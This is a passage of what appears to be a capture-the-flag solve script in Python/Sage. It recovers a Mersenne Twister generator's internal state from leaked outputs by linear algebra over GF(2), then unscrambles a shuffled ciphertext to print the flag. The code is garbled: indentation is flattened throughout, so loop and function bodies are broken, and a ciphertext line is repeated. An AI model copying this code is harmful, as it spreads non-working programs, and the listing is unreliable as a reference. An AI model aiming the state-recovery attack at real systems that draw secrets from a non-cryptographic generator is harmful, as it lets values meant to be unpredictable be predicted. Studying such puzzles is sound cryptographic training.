2478461428010185950063222224859982397153536527078581818291026521376862563009669136823809309127444143642673463208329361566308965293931266918196509026968543210064758347471246933113880162067519147262120645556641685197207047017759694064455060486281732683369694416564529492377163716345666241275926864922933171087108464358560211280941258697553522999266180689771179727292478771528221828851087567288839446172973694751012301360534171677733326606738089910275045432153788159230039696414358460436841602367381212353442816939675481067398292449946144405092354544850059304240577087356525899638198286468890191905940391258948679170390872430049524454817902695192174810012823951487132448131147778173534582079047573969695541089656254494953917746391729239764270786159530911865799259089144893340544019903380236730096930510948311431664625701812394224108355031348983767807007733995475203929460297531830490680846870035768250706455068456396334167349991040356791060481433668917495028306239719492735659808613643729867579857349355122376151990028116090613848018520522180698735212767495845988215952380311723140188953600368421317307115717372457501814237336740158617839714895844957819058335596849089973521915138404898088143552838334259663978278219327462108589459385899936933033590983574142032933324318927911890125907745125415285798799105530150785456202008388274097343913758794377987872768886339692168774118500460401470497790982170128141832738487277992704865618776698531872303791378736997573603036100098971532260222130994641985774305486234979211180329206484393237755281202654908807836494268032588469956586716574623054373853676060777780197200492259764149326966747483207571822670401570709160125427927195543385833197997978702295065602080525707398489721265792076256922889988560399502486991785445062061460672236493808356657152300669412399328409760246210387834338912933769395441870485774327737818508553732802388180761694142742042964001434043601041144625674461214793829972264525885941186575615217273991850163942264811525882604106881908363769928217600051223717201947136231968415848044744474281498298957726186753431215269507321805270052778556811511980874699282662907056554402480904580169516559538216392351173091883441891607626462557361134362740046358642201188427094689840558512721672012304580653503208840304566592466300203607983416437762350170466124829501124888762570873134134213950286972435708743564005936867142074772153478519856332130182123520084539527285574304599545645392002942661422250871599164382198478679901087658037827204190354503412285407799905474501153421079698984575159483134766387822378103803433599740550121804420653196302569920093145544532220531107782917887209130431012125552695034836034185047067326711077432723144332970596459355609117758439373083370085174578039829567702065388412723720292451931407638929074433294867067812882674520842748717297122444477867255523551832264816501540483010927336323563407428875048110936932133778257192406090187127172094554944548966329662641419042835092529355037357386093634896695932363708039821469338663314461436450908042186769072187268145069579756649696849981676364231931604714583809341713707219055247479653248424128544144545947424377402338229784169585279142084829555450236705376851288238731729768068428271237677964366905196935722944638218205931434731904109882014664652759645959371898949487300643707583744559952690450344614412461417591800483386921320530809237552281364618318594473804432590562468160117595272656725615802510107325760661561079343962125426744218871939196710181026897980078141920988235351415044551317578490754118804749165975894016505409390844062060028941604653878185582599032667959036429725924232941469263326353068145244808076568900497747172317041455727390079072969862893686010604759845470389930035725699372069559369810605128343708422439234650907531173725146444987385722370497088235384491930636269563984872141157485720925361530642765388373189075507980495838688064146115160226038643055659624122211567738061135537839985700945316654234791732682545564489284192346768545308382695839487097631067536886406430379115297019613758386433439672594062059682694079538310265728673800061679012209864122810657231573862064831536614619574958883295226021688953682076869363345338388197948013325224897171199708338473670892392317330187578938134262639370272395368653547105078041663335625740377268391401135556647689821556159565311060931009729254442622790349828965979939000391555466376502822227509927802776246004396874915461629678844701775744322142498901374447391767675442115844473244665993898581112624180236027979489508415176900978549876311339598005664940334460083100712835230851859311666413963296894887994552731984601621609846509659638381394337394062813836175696154228766792597888196115903622293677491319485870597771257210897437815934820082933124015647249436688864274331900509908481698145094449067375676528933942279038838563423823884900289677915579824146082390954266834471175956313778453814060119691398710720689085758791466226225762543591370329144706415171050851661675785510003777925152328720809158576440802021714017825707601419487298473299703156511815459448914505862019500821751317490526865631996154165747978597812922432590371048023310017203060092344405806613937640514811171581563443248712048158
c = ')9Lsu_4s_eb__otEli_nhe_tes5gii5sT@omamkn__ari{efm0__rmu_nt(0Eu3_En_og5rfoh}nkeoToy_bthguuEh7___u'

gift = long_to_bytes(gift)
RNG = Random()

def construct_a_row(RNG):
 row = []
 for i in range(len(gift)//2):
 RNG.getrandbits(8)
 if (i % 128 == 0):
 row += list(map(int, (bin(RNG.getrandbits(16) >> 1)[2:].zfill(15))))
 else:
 row += list(map(int, (bin(RNG.getrandbits(16) >> 8)[2:].zfill(8))))
 return row

L = []
for i in trange(19968):
 state = [0]*624
 temp = "0"*i + "1"*1 + "0"*(19968-1-i)
 for j in range(624):
 state[j] = int(temp[32*j:32*j+32],2)
 RNG.setstate((3,tuple(state+[624]),None))
 L.append(construct_a_row(RNG))

L = Matrix(GF(2),L)
R = []
for i in range(0, len(gift), 2):
 if (i % 256 == 0):
 R += list(map(int, (bin((gift[i]*256 + gift[i+1]) >> 1)[2:].zfill(15))))
 else:
 R += list(map(int, (bin(gift[i])[2:].zfill(8))))

R = vector(GF(2),R)

print('[+] rank: ', L.rank())
s = L.solve_left(R)
from copy import deepcopy, copy
s = L.stack(R).left_kernel()
s = s.basis()
s = matrix(s)
c = ')9Lsu_4s_eb__otEli_nhe_tes5gii5sT@omamkn__ari{efm0__rmu_nt(0Eu3_En_og5rfoh}nkeoToy_bthguuEh7___u'

mark = deepcopy(s[0])

for _ in range(2^6):
 nnum = deepcopy(mark)
 index = _
 for j in range(1,7):
 nnum += int(index%2) * s[j]
 index //= 2

 init = str(nnum[0]) + '0' * 31 + "".join(list(map(str,nnum[1:-1])))
 state = []
 for i in range(624):
 state.append(int(init[32*i:32*i+32],2))

 RNG1 = Random()
 RNG1.setstate((3,tuple(state+[624]),None))

 for i in range(3108):
 RNG1.getrandbits(8)
 r2 = RNG1.getrandbits(16)
 assert r2 >> 8 == gift[2*i]
 x = [i for i in range(len(c))]

 for i in range(2025):
 RNG1.shuffle(x)

 flag = ""
 for i in range(len(c)):
 flag += c[x.index(i)]
 print(flag)
```
